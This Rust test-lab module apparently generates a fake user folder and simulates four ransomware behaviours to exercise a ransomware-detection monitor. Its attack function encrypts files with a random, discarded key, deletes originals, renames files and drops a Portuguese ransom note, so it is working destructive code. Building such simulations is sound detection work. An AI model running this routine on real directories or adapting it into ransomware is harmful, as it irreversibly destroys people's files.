//! Laboratório da Fase 11: uma pasta de usuário plausível e ataques com
//! cifragem real (XChaCha20-Poly1305 do `panda-crypto`, chave aleatória).
//! Também usado pelos testes do monitor (`#[path]`).
#![allow(dead_code, clippy::unwrap_used, clippy::expect_used)]

use panda_crypto::{SecretKey, random, seal};
use std::path::{Path, PathBuf};

/// Gerador determinístico simples (corpus reprodutível).
pub struct Rng(u64);

impl Rng {
    pub fn new(seed: u64) -> Self {
        Self(seed.wrapping_mul(0x9E37_79B9_7F4A_7C15) | 1)
    }
    pub fn next(&mut self) -> u64 {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        self.0
    }
    pub fn below(&mut self, n: u64) -> u64 {
        self.next() % n
    }
}

const WORDS: &[&str] = &[
    "contrato",
    "cliente",
    "pagamento",
    "relatório",
    "mensal",
    "fornecedor",
    "nota",
    "fiscal",
    "valor",
    "total",
    "entrega",
    "prazo",
    "reunião",
    "projeto",
    "orçamento",
    "estoque",
    "produto",
    "serviço",
    "conta",
    "banco",
    "saldo",
    "data",
    "assinatura",
    "documento",
    "planilha",
    "venda",
    "compra",
    "imposto",
    "recibo",
    "endereço",
    "telefone",
    "e-mail",
];

/// Texto em português (entropia de texto comum, ~4–5 bits/byte).
pub fn prose(rng: &mut Rng, len: usize) -> Vec<u8> {
    let mut s = String::with_capacity(len + 32);
    while s.len() < len {
        s.push_str(WORDS[rng.below(WORDS.len() as u64) as usize]);
        match rng.below(12) {
            0 => s.push_str(".\r\n"),
            1 => s.push_str(", "),
            2 => s.push_str(&format!(" {} ", rng.below(100_000))),
            _ => s.push(' '),
        }
    }
    s.into_bytes()
}

/// Bytes de alta entropia (corpo comprimido de jpg/zip/xlsx...).
pub fn noise(len: usize) -> Vec<u8> {
    let mut v = vec![0u8; len];
    random(&mut v).unwrap();
    v
}

fn with_header(header: &[u8], body_len: usize) -> Vec<u8> {
    let mut v = header.to_vec();
    v.extend(noise(body_len));
    v
}

/// Conteúdo plausível para a extensão (assinatura real do tipo; corpo de
/// alta entropia onde o tipo real é comprimido).
pub fn file_for(ext: &str, rng: &mut Rng) -> Vec<u8> {
    let size = 2048 + rng.below(60 * 1024) as usize;
    match ext {
        "txt" | "csv" | "md" => prose(rng, size),
        "docx" | "xlsx" | "pptx" => with_header(b"PK\x03\x04\x14\x00\x06\x00\x08\x00", size),
        "jpg" => with_header(b"\xFF\xD8\xFF\xE0\x00\x10JFIF\x00\x01\x01", size),
        "png" => with_header(b"\x89PNG\r\n\x1A\n\x00\x00\x00\x0DIHDR", size),
        "pdf" => {
            let mut v =
                b"%PDF-1.7\r\n%\xE2\xE3\xCF\xD3\r\n1 0 obj\r\n<< /Type /Catalog >>\r\n".to_vec();
            v.extend(prose(rng, size / 3));
            v.extend(b"\r\nstream\r\n");
            v.extend(noise(size / 2));
            v.extend(b"\r\nendstream\r\n%%EOF\r\n");
            v
        }
        other => panic!("tipo sem gerador: {other}"),
    }
}

const EXTS: &[&str] = &[
    "txt", "csv", "md", "docx", "xlsx", "pptx", "jpg", "png", "pdf", "txt",
];

/// Pasta de usuário: 6 subpastas × 10 arquivos de tipos variados.
pub fn user_folder(root: &Path, seed: u64) {
    let mut rng = Rng::new(seed);
    for d in [
        "Documentos",
        "Planilhas",
        "Fotos",
        "Contratos",
        "Notas",
        "Projeto X",
    ] {
        let dir = root.join(d);
        std::fs::create_dir_all(&dir).unwrap();
        for (i, ext) in EXTS.iter().enumerate() {
            let name = format!("{} {i:02}.{ext}", d.to_lowercase());
            std::fs::write(dir.join(name), file_for(ext, &mut rng)).unwrap();
        }
    }
}

/// Todos os arquivos (sem pastas), em ordem.
pub fn files(root: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    let mut stack = vec![root.to_path_buf()];
    while let Some(d) = stack.pop() {
        for e in std::fs::read_dir(&d).unwrap() {
            let p = e.unwrap().path();
            if p.is_dir() {
                stack.push(p);
            } else {
                out.push(p);
            }
        }
    }
    out.sort();
    out
}

/// As quatro formas de ataque do laboratório.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Attack {
    /// Cifra cada arquivo no lugar (mesmo nome, mesma extensão).
    InPlace,
    /// Grava `nome.ext.cifrado` e apaga o original.
    NewExtension,
    /// Grava com nome aleatório e extensão nunca vista, apaga o original e
    /// deixa um bilhete de resgate em cada pasta.
    RandomNamesWithNote,
    /// Cifra só os primeiros 16 KiB de cada arquivo, no lugar (o tamanho
    /// não muda), como os ataques "rápidos".
    Partial,
}

impl Attack {
    pub const ALL: [Self; 4] = [
        Self::InPlace,
        Self::NewExtension,
        Self::RandomNamesWithNote,
        Self::Partial,
    ];
}

pub const NOTE_NAME: &str = "COMO_RECUPERAR_SEUS_ARQUIVOS.txt";
const NOTE: &[u8] = b"Seus arquivos foram cifrados. Para recuperar, siga as instrucoes.\r\n";

/// Fluxo XChaCha20 sobre `data` (mesmo tamanho): o texto cifrado do AEAD
/// sem o nonce e a tag.
fn keystream_xor(key: &SecretKey, data: &[u8]) -> Vec<u8> {
    let sealed = seal(key, b"", data).unwrap();
    // nonce (24) || cifrado (len) || tag (16)
    sealed[24..24 + data.len()].to_vec()
}

/// Executa o ataque em `root`. Devolve quantos arquivos foram atingidos.
pub fn attack(root: &Path, kind: Attack) -> usize {
    let key = SecretKey::generate().unwrap();
    let targets = files(root);
    let mut rng = Rng::new(0xBAD);
    let mut dirs = std::collections::BTreeSet::new();
    for p in &targets {
        let data = std::fs::read(p).unwrap();
        match kind {
            Attack::InPlace => std::fs::write(p, seal(&key, b"", &data).unwrap()).unwrap(),
            Attack::NewExtension => {
                let mut name = p.file_name().unwrap().to_os_string();
                name.push(".cifrado");
                std::fs::write(p.with_file_name(name), seal(&key, b"", &data).unwrap()).unwrap();
                std::fs::remove_file(p).unwrap();
            }
            Attack::RandomNamesWithNote => {
                let name = format!("{:016x}.xq7", rng.next());
                std::fs::write(p.with_file_name(name), seal(&key, b"", &data).unwrap()).unwrap();
                std::fs::remove_file(p).unwrap();
                dirs.insert(p.parent().unwrap().to_path_buf());
            }
            Attack::Partial => {
                let n = data.len().min(16 * 1024);
                let mut out = keystream_xor(&key, &data[..n]);
                out.extend_from_slice(&data[n..]);
                std::fs::write(p, out).unwrap();
            }
        }
    }
    for d in dirs {
        std::fs::write(d.join(NOTE_NAME), NOTE).unwrap();
    }
    targets.len()
}
